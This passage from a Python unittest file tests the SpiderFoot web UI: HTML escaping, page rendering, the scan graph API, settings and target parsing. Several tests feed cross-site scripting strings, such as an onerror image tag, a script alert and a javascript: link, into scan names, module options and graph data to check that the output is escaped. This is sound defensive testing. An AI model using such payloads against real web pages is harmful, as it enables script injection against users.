        scan_history = sfwebui.scanhistory(None)
        self.assertIsInstance(scan_history, dict)
        self.assertEqual("No scan specified", scan_history.get('error').get('message'))
        scan_history = sfwebui.scanhistory("example scan id")
        self.assertIsInstance(scan_history, list)

    def test_scan_history_should_return_a_list(self):
        """
        Test scanhistory(self, id)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_history = sfwebui.scanhistory("example scan id")
        self.assertIsInstance(scan_history, list)

    def test_scan_element_type_discovery_should_return_a_dict(self):
        """
        Test scanelementtypediscovery(self, id, eventType)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_element_type_discovery = sfwebui.scanelementtypediscovery(None, None)
        self.assertIsInstance(scan_element_type_discovery, dict)
        scan_element_type_discovery = sfwebui.scanelementtypediscovery('', '')
        self.assertIsInstance(scan_element_type_discovery, dict)

    # ------------------------------------------------------------------
    # Gaia UI: escaping, helpers and the endpoints added with it

    def _webui(self, modules=None):
        opts = self.default_options
        opts['__modules__'] = modules if modules is not None else dict()
        opts['__globaloptdescs__'] = dict()
        return SpiderFootWebUi(self.web_default_options, opts)

    def _scan(self, name, target, events=()):
        """Create a scan in the test database; returns its ID."""
        dbh = SpiderFootDb(self.default_options, init=True)
        scan_id = SpiderFootHelpers.genScanInstanceId()
        dbh.scanInstanceCreate(scan_id, name, target)
        dbh.scanConfigSet(scan_id, {'_modulesenabled': 'sfp__stor_db,sfp_dnsresolve', '_debug': '0'})
        root = SpiderFootEvent("ROOT", target, "", None)
        dbh.scanEventStore(scan_id, root)
        stored = []
        for etype, data in events:
            event = SpiderFootEvent(etype, data, "sfp_dnsresolve", root)
            dbh.scanEventStore(scan_id, event)
            stored.append(event.hash)
        dbh.scanInstanceSet(scan_id, status="FINISHED")
        self.addCleanup(dbh.scanInstanceDelete, scan_id)
        return scan_id, stored

    def test_sentence_case_keeps_acronyms_and_proper_nouns(self):
        cases = {
            "Affiliate - Internet Name": "Affiliate - internet name",
            "IP Address": "IP address",
            "Raw Data from RIRs/APIs": "Raw data from RIRs/APIs",
            "Name Server (DNS NS Records)": "Name server (DNS NS records)",
            "Malicious E-mail Address": "Malicious e-mail address",
            "Bitcoin Address": "Bitcoin address",
            "Bitcoin Cash Balance": "Bitcoin Cash balance",
            "Tron Address": "Tron address",
            "TON Balance": "TON balance",
            "XRP Address": "XRP address",
            "Malicious Cryptocurrency Address": "Malicious cryptocurrency address",
            "Blacklisted Co-Hosted Site": "Blacklisted co-hosted site",
            "URL (Uses Javascript)": "URL (uses Javascript)",
            "": "",
        }
        for given, expected in cases.items():
            with self.subTest(given=given):
                self.assertEqual(sentence_case(given), expected)

    def test_sentence_case_of_address_types_is_the_coin_label(self):
        descriptions = {row[0]: row[1] for row in SpiderFootDb.eventDetails}
        for event_type, coin in COINS.items():
            with self.subTest(event_type=event_type):
                self.assertEqual(coin.label, sentence_case(descriptions[event_type]))

    def test_unescape_html_reverses_html_escape_exactly(self):
        for text in [HOSTILE, "a & b", "&lt;already&gt;", "\u202eexe.txt", "\"quoted\" 'single'"]:
            with self.subTest(text=text):
                self.assertEqual(unescape_html(html.escape(text)), text)
        self.assertEqual(unescape_html("&copy; stays"), "&copy; stays")
        self.assertEqual(unescape_html(None), "")

    def test_error_page_escapes_message(self):
        page = self._webui().error(HOSTILE)
        self.assertIn(html.escape(HOSTILE).replace("&#x27;", "&#39;"), page)
        self.assertNotIn("<script>alert", page)
        self.assertNotIn("<img src=x", page)

    def test_pages_use_the_gaia_kit_without_legacy_libraries(self):
        sfwebui = self._webui()
        for name, page in [("index", sfwebui.index()), ("newscan", sfwebui.newscan()), ("opts", sfwebui.opts()), ("error", sfwebui.error("x"))]:
            with self.subTest(page=name):
                self.assertIn("/static/gaia/css/gaia.css", page)
                self.assertIn('id="nav-link-scans"', page)
                for legacy in ["node_modules/bootstrap", "node_modules/jquery", "alertify", "tablesorter", "glyphicon"]:
                    self.assertNotIn(legacy, page)

    def test_newscan_lists_modules_escaped_with_api_key_mark(self):
        modules = {
            'sfp_fake': {
                'name': '<b>Fake</b> source', 'descr': HOSTILE, 'group': ['Passive'], 'labels': [], 'cats': [],
                'opts': {'api_key': '', 'checkaffiliates': True}, 'optdescs': {}, 'meta': {},
            },
            'sfp__stor_db': {'name': 'Storage', 'descr': 'Stores', 'group': [], 'opts': {}, 'optdescs': {}, 'meta': {}},
        }
        page = self._webui(modules).newscan()
        self.assertIn('id="scantarget"', page)
        self.assertIn('id="btn-run-scan"', page)
        self.assertIn('id="module_sfp_fake"', page)
        self.assertNotIn('id="module_sfp__stor_db"', page)
        self.assertIn("Needs an API key", page)
        self.assertIn("&lt;b&gt;Fake&lt;/b&gt; source", page)
        self.assertNotIn("<b>Fake</b>", page)
        self.assertNotIn("<script>alert", page)
        self.assertIn('value="Passive" id="usecase_passive"', page)
        self.assertIn("1 module", page)

    def test_opts_renders_switches_and_escapes_values(self):
        modules = {
            'sfp_fake': {
                'name': 'Fake', 'descr': 'A fake module', 'group': [], 'labels': ['apikey'], 'cats': ['Search Engines'],
                'opts': {'api_key': HOSTILE, 'enabled': True, 'count': 3, 'ports': [80, 443]},
                'optdescs': {'api_key': 'Fake API key.', 'enabled': 'On?', 'count': 'How many', 'ports': 'Ports'},
                'meta': {'dataSource': {'website': 'javascript:alert(1)', 'apiKeyInstructions': ['Visit https://example.com/keys', HOSTILE]}},
            },
        }
        page = self._webui(modules).opts()
        self.assertIn('data-opt="sfp_fake:enabled" data-kind="bool"', page)
        self.assertIn('value="80,443"', page)
        self.assertIn('<a href="https://example.com/keys"', page)
        self.assertNotIn('href="javascript:', page)
        self.assertNotIn("<script>alert", page)
        self.assertNotIn("<img src=x", page)
        self.assertIn('API key set', page)

    def test_scaninfo_escapes_hostile_scan_name_and_target(self):
        scan_id, _ = self._scan(HOSTILE, "example.com")
        page = self._webui().scaninfo(scan_id)
        self.assertIn('id="scanstatusbadge" data-status="FINISHED"', page)
        self.assertIn("&lt;img src=x onerror=alert(1)&gt;", page)
        self.assertNotIn("<script>alert", page)
        self.assertNotIn("<img src=x", page)
        for tab in ["btn-status", "btn-correlations", "btn-browse", "btn-graph", "btn-info", "btn-log"]:
            self.assertIn(f'id="{tab}"', page)

    def test_scaninfo_shows_pre_escaped_names_once(self):
        scan_id, _ = self._scan("&lt;b&gt;bold&lt;/b&gt;", "example.com")
        page = self._webui().scaninfo(scan_id)
        self.assertIn("&lt;b&gt;bold&lt;/b&gt;", page)
        self.assertNotIn("&amp;lt;b&amp;gt;", page)

    def test_clonescan_quotes_name_targets_once(self):
        scan_id, _ = self._scan("people", "John Smith")
        page = self._webui().clonescan(scan_id)
        self.assertIn("John Smith", page)
        self.assertNotIn("&amp;quot;", page)
        self.assertIn('data-start="module"', page)

    def test_targettype_reports_the_type_startscan_would_use(self):
        sfwebui = self._webui()
        self.assertEqual(sfwebui.targettype("spiderfoot.net")['type'], "INTERNET_NAME")
        self.assertEqual(sfwebui.targettype("1.2.3.4")['type'], "IP_ADDRESS")
        self.assertEqual(sfwebui.targettype('"John Smith"')['type'], "HUMAN_NAME")
        self.assertIsNone(sfwebui.targettype("not a target")['type'])
        self.assertIsNone(sfwebui.targettype(None)['type'])
        self.assertIsNone(sfwebui.targettype("   ")['type'])

    def test_scaneventresults_filterfp_takes_query_strings(self):
        scan_id, hashes = self._scan("fp", "example.com", [("INTERNET_NAME", "a.example.com"), ("INTERNET_NAME", "b.example.com")])
        SpiderFootDb(self.default_options).scanResultsUpdateFP(scan_id, [hashes[0]], "1")
        sfwebui = self._webui()
        everything = sfwebui.scaneventresults(scan_id, "INTERNET_NAME")
        self.assertEqual(len(everything), 2)
        self.assertEqual(len(sfwebui.scaneventresults(scan_id, "INTERNET_NAME", filterfp="0")), 2)
        self.assertEqual(len(sfwebui.scaneventresults(scan_id, "INTERNET_NAME", filterfp="false")), 2)
        kept = sfwebui.scaneventresults(scan_id, "INTERNET_NAME", filterfp="1")
        self.assertEqual([row[1] for row in kept], ["b.example.com"])
        self.assertEqual(len(sfwebui.scaneventresults(scan_id, "INTERNET_NAME", filterfp=True)), 1)

    def test_scan_config_leaves_module_instances_behind(self):
        class Live:
            # copied freely, like a plugin instance, but must never be pickled
            def __deepcopy__(self, memo):
                return self

            def __reduce__(self):
                raise AssertionError("a module instance was pickled")

        modules = {'sfp_fake': {'name': 'Fake', 'descr': '', 'opts': {'a': 1}, 'optdescs': {}, 'object': Live()}}
        sfwebui = self._webui(modules)
        cfg = sfwebui.scanConfig()
        self.assertNotIn('object', cfg['__modules__']['sfp_fake'])
        self.assertEqual(cfg['__modules__']['sfp_fake']['opts'], {'a': 1})
        self.assertIn('object', sfwebui.config['__modules__']['sfp_fake'])
        cfg['__modules__']['sfp_fake']['opts']['a'] = 2
        self.assertEqual(sfwebui.config['__modules__']['sfp_fake']['opts']['a'], 1)
        pickle.dumps(cfg)

    def test_wait_for_scan_gives_up_when_the_process_died(self):
        class Dead:
            def is_alive(self):
                return False

        sfwebui = self._webui()
        dbh = SpiderFootDb(self.default_options)
        self.assertFalse(sfwebui.waitForScan(dbh, "NOSUCHSCAN", Dead()))
        scan_id, _ = self._scan("exists", "example.com")
        self.assertTrue(sfwebui.waitForScan(dbh, scan_id, Dead()))

    # ------------------------------------------------------------------
    # Scan graph: scangraph, scangraphnode, scangraphexpand

    BLOB = "{\"notices\": [" + ",".join("\"lorem ipsum dolor sit amet %d\"" % n for n in range(800)) + "]}"
    RTL = "\u202eexe.txt \u2067\u0645\u0631\u062d\u0628\u0627\u2069 \U0001F575\ufe0f \u0130stanbul"

    def _graph_scan(self):
        """A small scan with a chain, a shared value, hostile values and a false positive.

        ROOT example.com
          INTERNET_NAME example.com (sfp_dnsresolve, folded into the root)
            INTERNET_NAME www.example.com (sfp_dnsresolve)
              IP_ADDRESS 192.0.2.1 (sfp_dnsresolve)
                TCP_PORT_OPEN 192.0.2.1:443 (sfp_portscan_tcp)
              WEBSERVER_BANNER nginx (sfp_webserver)
            INTERNET_NAME api.example.com (sfp_crt)
              IP_ADDRESS 192.0.2.1 (sfp_dnsresolve: the same node as above)
              WEBSERVER_BANNER nginx (sfp_webserver: the same node again)
            INTERNET_NAME <script>.example.com, RAW_RIR_DATA blob, RAW_DNS_RECORDS rtl,
            AFFILIATE_INTERNET_NAME partner.example.net, INTERNET_NAME old.example.com (false positive)
        """
        dbh = SpiderFootDb(self.default_options, init=True)
        scan_id = SpiderFootHelpers.genScanInstanceId()
        dbh.scanInstanceCreate(scan_id, HOSTILE, "example.com")
        root = SpiderFootEvent("ROOT", "example.com", "", None)
        dbh.scanEventStore(scan_id, root)
        events = {}

        def add(key, etype, data, module, source):
            event = SpiderFootEvent(etype, data, module, source)
            dbh.scanEventStore(scan_id, event)
            events[key] = event
            return event

        target = add("target", "INTERNET_NAME", "example.com", "SpiderFoot UI", root)
        www = add("www", "INTERNET_NAME", "www.example.com", "sfp_dnsresolve", target)
        api = add("api", "INTERNET_NAME", "api.example.com", "sfp_crt", target)
        ip = add("ip", "IP_ADDRESS", "192.0.2.1", "sfp_dnsresolve", www)
        add("ip2", "IP_ADDRESS", "192.0.2.1", "sfp_dnsresolve", api)
        add("port", "TCP_PORT_OPEN", "192.0.2.1:443", "sfp_portscan_tcp", ip)
        add("banner", "WEBSERVER_BANNER", "nginx", "sfp_webserver", www)
        add("banner2", "WEBSERVER_BANNER", "nginx", "sfp_webserver", api)
        add("hostile", "INTERNET_NAME", f"{HOSTILE}.example.com", "sfp_crt", target)
        add("blob", "RAW_RIR_DATA", self.BLOB, "sfp_whois", target)
        add("rtl", "RAW_DNS_RECORDS", self.RTL, "sfp_dnsresolve", target)
        add("affiliate", "AFFILIATE_INTERNET_NAME", "partner.example.net", "sfp_crt", target)
        old = add("old", "INTERNET_NAME", "old.example.com", "sfp_crt", target)
        dbh.scanResultsUpdateFP(scan_id, [old.hash], "1")
        dbh.scanInstanceSet(scan_id, status="FINISHED")
        self.addCleanup(dbh.scanInstanceDelete, scan_id)
        return scan_id, events

    def _graph_webui(self):
        return self._webui({
            'sfp_dnsresolve': {'name': 'DNS Resolver', 'descr': '', 'opts': {}, 'optdescs': {}},
            'sfp_crt': {'name': 'Certificate Transparency', 'descr': '', 'opts': {}, 'optdescs': {}},
        })

    @staticmethod
    def _by_value(graph):
        return {node['value']: node for node in graph['nodes']}

    def test_graph_label_strips_markers_collapses_space_and_cuts(self):
        self.assertEqual(graph_label("Twitter: <SFURL>https://x.example/a</SFURL>"), ("Twitter: https://x.example/a", False))
        self.assertEqual(graph_label("a\n\n  b\tc "), ("a b c", False))
        label, cut = graph_label("x" * 1000)
        self.assertTrue(cut)
        self.assertEqual(len(label), GRAPH_LABEL_MAX)
        self.assertTrue(label.endswith("\u2026"))
        self.assertEqual(graph_label(HOSTILE), (HOSTILE, False))
        self.assertEqual(graph_label(None), ("", False))

    def test_graph_node_id_is_stable_and_url_safe(self):
        self.assertEqual(graph_node_id("IP_ADDRESS", "192.0.2.1"), graph_node_id("IP_ADDRESS", "192.0.2.1"))
        self.assertNotEqual(graph_node_id("IP_ADDRESS", "192.0.2.1"), graph_node_id("IP_ADDRESS", "192.0.2.2"))
        self.assertNotEqual(graph_node_id("IP_ADDRESS", "x"), graph_node_id("INTERNET_NAME", "x"))
        self.assertRegex(graph_node_id("RAW_RIR_DATA", HOSTILE + self.RTL), r"^[0-9a-f]{20}$")

    def test_registrable_domain(self):
        cases = {
            "www.example.com": "example.com",
            "a.b.example.com.tr": "example.com.tr",
            "shop.example.co.uk": "example.co.uk",
            "example.org": "example.org",
            "192.0.2.1": None,
            "localhost": None,
            HOSTILE: None,
            "": None,
            None: None,
        }
        for host, expected in cases.items():
            with self.subTest(host=host):
                self.assertEqual(registrable_domain(host), expected)

    def test_scangraph_builds_nodes_links_and_root(self):
        scan_id, _ = self._graph_scan()
        graph = self._graph_webui().scangraph(scan_id)
        self.assertEqual(graph['root'], 'ROOT')
        self.assertEqual(graph['scan']['name'], HOSTILE)
        nodes = self._by_value(graph)
        root = next(n for n in graph['nodes'] if n['id'] == 'ROOT')
        self.assertTrue(root['root'])
        self.assertEqual(root['value'], 'example.com')
        self.assertEqual(root['type'], 'INTERNET_NAME')
        self.assertEqual(root['depth'], 0)
        # the target's own INTERNET_NAME event is folded into the root, not a second node
        self.assertEqual(sum(1 for n in graph['nodes'] if n['value'] == 'example.com'), 1)
        # one node per distinct (type, value): two IP events, two banner events
        self.assertEqual(nodes['192.0.2.1']['events'], 2)
        self.assertEqual(nodes['nginx']['events'], 2)
        self.assertEqual(nodes['192.0.2.1']['degree'], 3)
        self.assertEqual(nodes['192.0.2.1']['depth'], 2)
        self.assertEqual(nodes['192.0.2.1:443']['depth'], 3)
        for key in ['id', 'type', 'typeLabel', 'value', 'valueTruncated', 'length', 'module', 'modules', 'firstSeen',
                    'lastSeen', 'fp', 'degree', 'depth', 'cluster', 'shared', 'events', 'risk', 'category']:
            self.assertIn(key, nodes['www.example.com'])
        self.assertEqual(nodes['www.example.com']['typeLabel'], 'Internet name')
        self.assertEqual(nodes['www.example.com']['module'], 'sfp_dnsresolve')
        self.assertRegex(nodes['www.example.com']['firstSeen'], r"^\d{4}-\d\d-\d\d \d\d:\d\d:\d\d$")
        self.assertEqual(nodes['www.example.com']['cluster'], 'example.com')
        self.assertEqual(nodes['partner.example.net']['cluster'], 'example.net')
        self.assertTrue(nodes['old.example.com']['fp'])
        self.assertFalse(nodes['www.example.com']['fp'])
        # links run from source to child, named after the module that found them
        ids = {n['id'] for n in graph['nodes']}
        links = {(l['source'], l['target']): l for l in graph['links']}
        for link in graph['links']:
            self.assertIn(link['source'], ids)
            self.assertIn(link['target'], ids)
            self.assertNotEqual(link['source'], link['target'])
        www_ip = links[(nodes['www.example.com']['id'], nodes['192.0.2.1']['id'])]
        self.assertEqual(www_ip['relation'], 'DNS Resolver')
        self.assertEqual(www_ip['module'], 'sfp_dnsresolve')
        self.assertFalse(www_ip['derived'])
        self.assertEqual(links[('ROOT', nodes['api.example.com']['id'])]['relation'], 'Certificate Transparency')
        # a module the server does not know is named from its ID
        self.assertEqual(links[(nodes['192.0.2.1']['id'], nodes['192.0.2.1:443']['id'])]['relation'], 'Portscan tcp')
        # associations are drawn dashed
        self.assertTrue(links[('ROOT', nodes['partner.example.net']['id'])]['derived'])
        self.assertFalse(graph['truncated'])
        self.assertEqual(graph['totals']['nodes'], len(graph['nodes']))
        self.assertEqual(graph['totals']['events'], 14)
        self.assertEqual({c['id'] for c in graph['clusters']}, {'example.com', 'example.net'})

    def test_scangraph_sends_hostile_values_as_data_and_cuts_long_ones(self):
        scan_id, _ = self._graph_scan()
        graph = self._graph_webui().scangraph(scan_id)
        nodes = {n['type'] + n['value'][:12]: n for n in graph['nodes']}
        hostile = next(n for n in graph['nodes'] if n['value'].startswith(HOSTILE))
        # JSON carries the value exactly; the page sets it as text, so escaping here would show "&lt;"
        self.assertEqual(hostile['value'], f"{HOSTILE}.example.com")
        self.assertFalse(hostile['valueTruncated'])
        blob = next(n for n in graph['nodes'] if n['type'] == 'RAW_RIR_DATA')
        self.assertTrue(blob['valueTruncated'])
        self.assertEqual(len(blob['value']), GRAPH_LABEL_MAX)
        self.assertEqual(blob['length'], len(self.BLOB))
        self.assertGreater(blob['length'], 20000)
        rtl = next(n for n in graph['nodes'] if n['type'] == 'RAW_DNS_RECORDS')
        self.assertEqual(rtl['value'], self.RTL)
        self.assertIn('INTERNET_NAME', {n['type'] for n in nodes.values()})
        self.assertIn(json.dumps(HOSTILE)[1:-1], json.dumps(graph))

    def test_scangraph_prunes_by_depth_then_degree(self):
        scan_id, _ = self._graph_scan()
        sfwebui = self._graph_webui()
        shallow = sfwebui.scangraph(scan_id, depth="1")
        self.assertTrue(all(n['depth'] <= 1 for n in shallow['nodes']))
        self.assertNotIn('192.0.2.1', self._by_value(shallow))
        self.assertEqual(shallow['totals']['withinDepth'], len(shallow['nodes']))

        small = sfwebui.scangraph(scan_id, maxnodes="3")
        self.assertEqual(len(small['nodes']), 3)
        self.assertTrue(small['truncated'])
        self.assertEqual(small['nodes'][0]['id'], 'ROOT')
        # nearest the root first, then the best connected: www and api (degree 3) before the leaves
        self.assertEqual({n['value'] for n in small['nodes'][1:]}, {'www.example.com', 'api.example.com'})
        ids = {n['id'] for n in small['nodes']}
        self.assertTrue(all(l['source'] in ids and l['target'] in ids for l in small['links']))

        # nonsense parameters fall back to the defaults and limits
        self.assertEqual(sfwebui.scangraph(scan_id, maxnodes="lots", depth="-4")['depth'], 1)
        self.assertEqual(sfwebui.scangraph(scan_id, maxnodes="999999")['maxNodes'], 10000)
        self.assertEqual(sfwebui.scangraph(scan_id, maxnodes="nope")['maxNodes'], 800)

    def test_scangraph_type_filter_bridges_hidden_nodes_and_filterfp(self):
        scan_id, _ = self._graph_scan()
        sfwebui = self._graph_webui()
        graph = sfwebui.scangraph(scan_id, types="TCP_PORT_OPEN, WEBSERVER_BANNER")
        self.assertEqual(graph['types'], ['TCP_PORT_OPEN', 'WEBSERVER_BANNER'])
        self.assertEqual({n['type'] for n in graph['nodes'] if n['id'] != 'ROOT'}, {'TCP_PORT_OPEN', 'WEBSERVER_BANNER'})
        port = self._by_value(graph)['192.0.2.1:443']
        bridged = [l for l in graph['links'] if l['target'] == port['id']]
        # the port's host and IP were filtered out, so it hangs off the root, through them
        self.assertEqual([(l['source'], l['via']) for l in bridged], [('ROOT', 'IP_ADDRESS')])
        self.assertEqual(bridged[0]['relation'], 'Portscan tcp')

        kept = sfwebui.scangraph(scan_id, filterfp="1")
        self.assertNotIn('old.example.com', self._by_value(kept))
        self.assertIn('old.example.com', self._by_value(sfwebui.scangraph(scan_id, filterfp="0")))

    def test_scangraph_errors(self):
        sfwebui = self._graph_webui()
        self.assertEqual(sfwebui.scangraph(None)['error']['http_status'], '400')
        self.assertEqual(sfwebui.scangraph("doesnotexist")['error']['http_status'], '404')
        self.assertEqual(sfwebui.scangraphnode("doesnotexist", "ROOT")['error']['http_status'], '404')
        self.assertEqual(sfwebui.scangraphnode(None, None)['error']['http_status'], '400')
        self.assertEqual(sfwebui.scangraphexpand("doesnotexist", "ROOT")['error']['http_status'], '404')
        scan_id, _ = self._graph_scan()
        self.assertEqual(sfwebui.scangraphnode(scan_id, "nosuchnode")['error']['http_status'], '404')
        self.assertEqual(sfwebui.scangraphexpand(scan_id, HOSTILE)['error']['http_status'], '404')

    def test_scangraphnode_sends_the_full_value_and_neighbours(self):
        scan_id, _ = self._graph_scan()
        sfwebui = self._graph_webui()
        graph = sfwebui.scangraph(scan_id)
        nodes = self._by_value(graph)
        blob = next(n for n in graph['nodes'] if n['type'] == 'RAW_RIR_DATA')
        detail = sfwebui.scangraphnode(scan_id, blob['id'])
        self.assertEqual(detail['value'], self.BLOB)
        self.assertFalse(detail['valueTruncated'])
        self.assertEqual(detail['label'], blob['value'])
        self.assertEqual(detail['modules'], [{'id': 'sfp_whois', 'name': 'Whois', 'events': 1}])

        ip = sfwebui.scangraphnode(scan_id, nodes['192.0.2.1']['id'])
        self.assertEqual(ip['typeLabel'], 'IP address')
        self.assertEqual(ip['events'], 2)
        self.assertEqual(len(ip['hashes']), 2)
        self.assertEqual({s['value'] for s in ip['sources']}, {'www.example.com', 'api.example.com'})
        directions = {(n['value'], n['direction']) for n in ip['neighbours']}
        self.assertEqual(directions, {('www.example.com', 'in'), ('api.example.com', 'in'), ('192.0.2.1:443', 'out')})
        self.assertEqual(ip['neighbourTotal'], 3)

        root = sfwebui.scangraphnode(scan_id, 'ROOT')
        self.assertTrue(root['root'])
        self.assertEqual(root['types'], ['INTERNET_NAME'])
        self.assertEqual(root['typeLabels'], ['Internet name'])
        self.assertEqual(root['sources'], [])
        self.assertIn(f"{HOSTILE}.example.com", {n['value'] for n in root['neighbours']})

    def test_scangraphexpand_returns_the_node_and_its_neighbours(self):
        scan_id, _ = self._graph_scan()
        sfwebui = self._graph_webui()
        nodes = self._by_value(sfwebui.scangraph(scan_id))
        www = nodes['www.example.com']['id']
        out = sfwebui.scangraphexpand(scan_id, www)
        self.assertEqual(out['node'], www)
        self.assertEqual(out['nodes'][0]['id'], www)
        self.assertEqual({n['value'] for n in out['nodes'][1:]}, {'example.com', '192.0.2.1', 'nginx'})
        self.assertEqual(out['total'], 3)
        self.assertFalse(out['truncated'])
        self.assertTrue(all(www in (l['source'], l['target']) for l in out['links']))
        one = sfwebui.scangraphexpand(scan_id, www, limit="1")
        self.assertEqual(len(one['nodes']), 2)
        self.assertTrue(one['truncated'])

    def test_scangraph_follows_new_results(self):
        scan_id, events = self._graph_scan()
        sfwebui = self._graph_webui()
        before = sfwebui.scangraph(scan_id)
        self.assertIs(sfwebui.scanGraph(scan_id), sfwebui.scanGraph(scan_id))
        dbh = SpiderFootDb(self.default_options)
        dbh.scanEventStore(scan_id, SpiderFootEvent("EMAILADDR", "ops@example.com", "sfp_email", events['www']))
        after = sfwebui.scangraph(scan_id)
        self.assertEqual(len(after['nodes']), len(before['nodes']) + 1)
        self.assertEqual(self._by_value(after)['ops@example.com']['cluster'], 'example.com')

    def test_scanviz_still_exports_json_and_gexf(self):
        scan_id, _ = self._graph_scan()
        sfwebui = self._graph_webui()
        data = json.loads(sfwebui.scanviz(scan_id, "0"))
        self.assertIn('nodes', data)
        self.assertIn('edges', data)
        for gexf in (sfwebui.scanviz(scan_id, "1"), sfwebui.scanvizmulti(scan_id, "1")):
            text = gexf.decode('utf-8') if isinstance(gexf, bytes) else gexf
            self.assertIn('<gexf', text)

    # ------------------------------------------------------------------
    # Fixes from the UI review: stop while starting, errors, rerun, settings

    def test_scanerrors_returns_error_lines_whatever_the_limit(self):
        scan_id, _ = self._scan("errors", "example.com")
        dbh = SpiderFootDb(self.default_options)
        for n in range(3):
            dbh.scanLogEvent(scan_id, "ERROR", f"failure {n} <b>", "sfp_dnsresolve")
        dbh.scanLogEvent(scan_id, "INFO", "fine", "sfp_dnsresolve")
        sfwebui = self._webui()
        self.assertEqual(len(sfwebui.scanerrors(scan_id)), 3)
        self.assertEqual(len(sfwebui.scanerrors(scan_id, None)), 3)
        self.assertEqual(len(sfwebui.scanerrors(scan_id, "")), 3)
        self.assertEqual(len(sfwebui.scanerrors(scan_id, "2")), 2)
        self.assertEqual(len(sfwebui.scanerrors(scan_id, "nonsense")), 3)
        row = sfwebui.scanerrors(scan_id, "1")[0]
        self.assertEqual(row[1], "sfp_dnsresolve")
        self.assertIn("&lt;b&gt;", row[2])  # the response shape is unchanged: escaped message

    def test_rerunscanmulti_redirects_instead_of_rendering(self):
        import cherrypy
        scan_id, _ = self._scan("rerun", "example.com")
        started = []

        class Process:
            def __init__(self, target=None, args=()):
                started.append(args)
                self.daemon = False

            def start(self):
                pass

        sfwebui = self._webui()
        sfwebui.waitForScan = lambda dbh, sid, process: True
        import sfwebui as module
        original = module.mp.Process
        module.mp.Process = Process
        try:
            with self.assertRaises(cherrypy.HTTPRedirect) as raised:
                sfwebui.rerunscanmulti(scan_id)
        finally:
            module.mp.Process = original
        self.assertEqual(raised.exception.status, 303)
        self.assertTrue(raised.exception.urls[0].endswith("/?rerunscans=1"))
        self.assertEqual(len(started), 1)
        self.assertIn("started again", sfwebui.index(rerunscans="1"))
        self.assertNotIn("started again", sfwebui.index())

    def test_savesettingsraw_stores_values_as_typed(self):
        sfwebui = self._webui()
        value = "Review <UA> 'quote' & \"dq\""
        result = json.loads(sfwebui.savesettingsraw(json.dumps({'_useragent': value, '_debug': True}), sfwebui.token))
        self.assertEqual(result, ["SUCCESS", ""])
        self.assertEqual(sfwebui.config['_useragent'], value)
        self.assertIs(sfwebui.config['_debug'], True)
        page = sfwebui.opts()
        # escaped once on the page (Mako writes &#39; and &#34;), never twice
        self.assertIn('value="Review &lt;UA&gt; &#39;quote&#39; &amp; &#34;dq&#34;"', page)
        self.assertNotIn("&amp;lt;UA", page)
        sfwebui.reset_settings()

    def test_targettype_and_startscan_take_an_as_prefix(self):
        sfwebui = self._webui()
        for target in ("AS15169", "as15169", " AS15169 ", "15169"):
            with self.subTest(target=target):
                self.assertEqual(sfwebui.targettype(target)['type'], "BGP_AS_OWNER")
        self.assertIsNone(sfwebui.targettype("ASX15169")['type'])

    def test_scancorrelationsexport_names_excel_files_xlsx(self):
        import cherrypy
        scan_id, _ = self._scan("corr", "example.com")
        self._webui().scancorrelationsexport(scan_id, "xlsx")
        self.assertTrue(cherrypy.response.headers['Content-Disposition'].endswith("corr-SpiderFoot-correlations.xlsx"))

    def test_scanexportlogs_says_when_a_scan_has_no_log(self):
        scan_id, _ = self._scan("quiet", "example.com")
        page = self._webui().scanexportlogs(scan_id)
        self.assertIn("no log lines", page)
        self.assertIn("Scan ID not found.", self._webui().scanexportlogs("NOSUCHSCAN"))

    def test_content_security_policy_allows_no_inline_script(self):
        import cherrypy
        self._webui()
        headers = dict(cherrypy.config.get("tools.response_headers.headers"))
        policy = headers["Content-Security-Policy"]
        script = next(part for part in policy.split(";") if part.strip().startswith("script-src"))
        self.assertEqual(script.strip(), "script-src 'self'")

    # ------------------------------------------------------------------
    # Names and targets are validated and stored as typed; stop states

    def _capture_scans(self, sfwebui):
        """Replace the scanner process: returns the list its (name, id, target, type, modules) land in."""
        import sfwebui as module
        started = []

        class Process:
            def __init__(self, target=None, args=()):
                started.append(args[1:6])
                self.daemon = False

            def start(self):
                pass

        original = module.mp.Process
        module.mp.Process = Process
        self.addCleanup(setattr, module.mp, 'Process', original)
        sfwebui.waitForScan = lambda dbh, sid, process: True
        return started

    def _json_request(self):
        import cherrypy
        cherrypy.request.headers['Accept'] = 'application/json'
        self.addCleanup(cherrypy.request.headers.pop, 'Accept', None)

    def test_parse_scan_target_validates_and_never_escapes(self):
        cases = {
            '"Conan O\'Brien"': ("Conan O'Brien", "HUMAN_NAME"),
            ' "Conan O\'Brien" ': ("Conan O'Brien", "HUMAN_NAME"),
            '"<b>user</b>"': ("<b>user</b>", "USERNAME"),
            'O\'Brien@Example.com': ("o'brien@example.com", "EMAILADDR"),
            'Spiderfoot.NET': ("spiderfoot.net", "INTERNET_NAME"),
            '1.2.3.4': ("1.2.3.4", "IP_ADDRESS"),
            '1.2.3.0/24': ("1.2.3.0/24", "NETBLOCK_OWNER"),
            '2001:db8::1': ("2001:db8::1", "IPV6_ADDRESS"),
            '2001:db8::/32': ("2001:db8::/32", "NETBLOCKV6_OWNER"),
            'AS15169': ("15169", "BGP_AS_OWNER"),
            '+15555550123': ("+15555550123", "PHONE_NUMBER"),
            '1BoatSLRHtKNngkdXEeobR76b53LETtpyT': ("1BoatSLRHtKNngkdXEeobR76b53LETtpyT", "BITCOIN_ADDRESS"),
            # cryptocurrency addresses keep their case
            ' TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t ': ("TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t", "TRON_ADDRESS"),
            '0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed': ("0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed", "ETHEREUM_ADDRESS"),
            'Ef_lZ1T4NCb2mwkme9h2rJfESCE0W34ma9lWp7-_uY3zXDvq': ("Ef_lZ1T4NCb2mwkme9h2rJfESCE0W34ma9lWp7-_uY3zXDvq",
                                                                 "TON_ADDRESS"),
            '0:CA6E321C7CCE9ECEDF0A8CA2492EC8592494AA5FB5CE0387DFF96EF6AF982A3E': (
                "0:CA6E321C7CCE9ECEDF0A8CA2492EC8592494AA5FB5CE0387DFF96EF6AF982A3E", "TON_ADDRESS"),
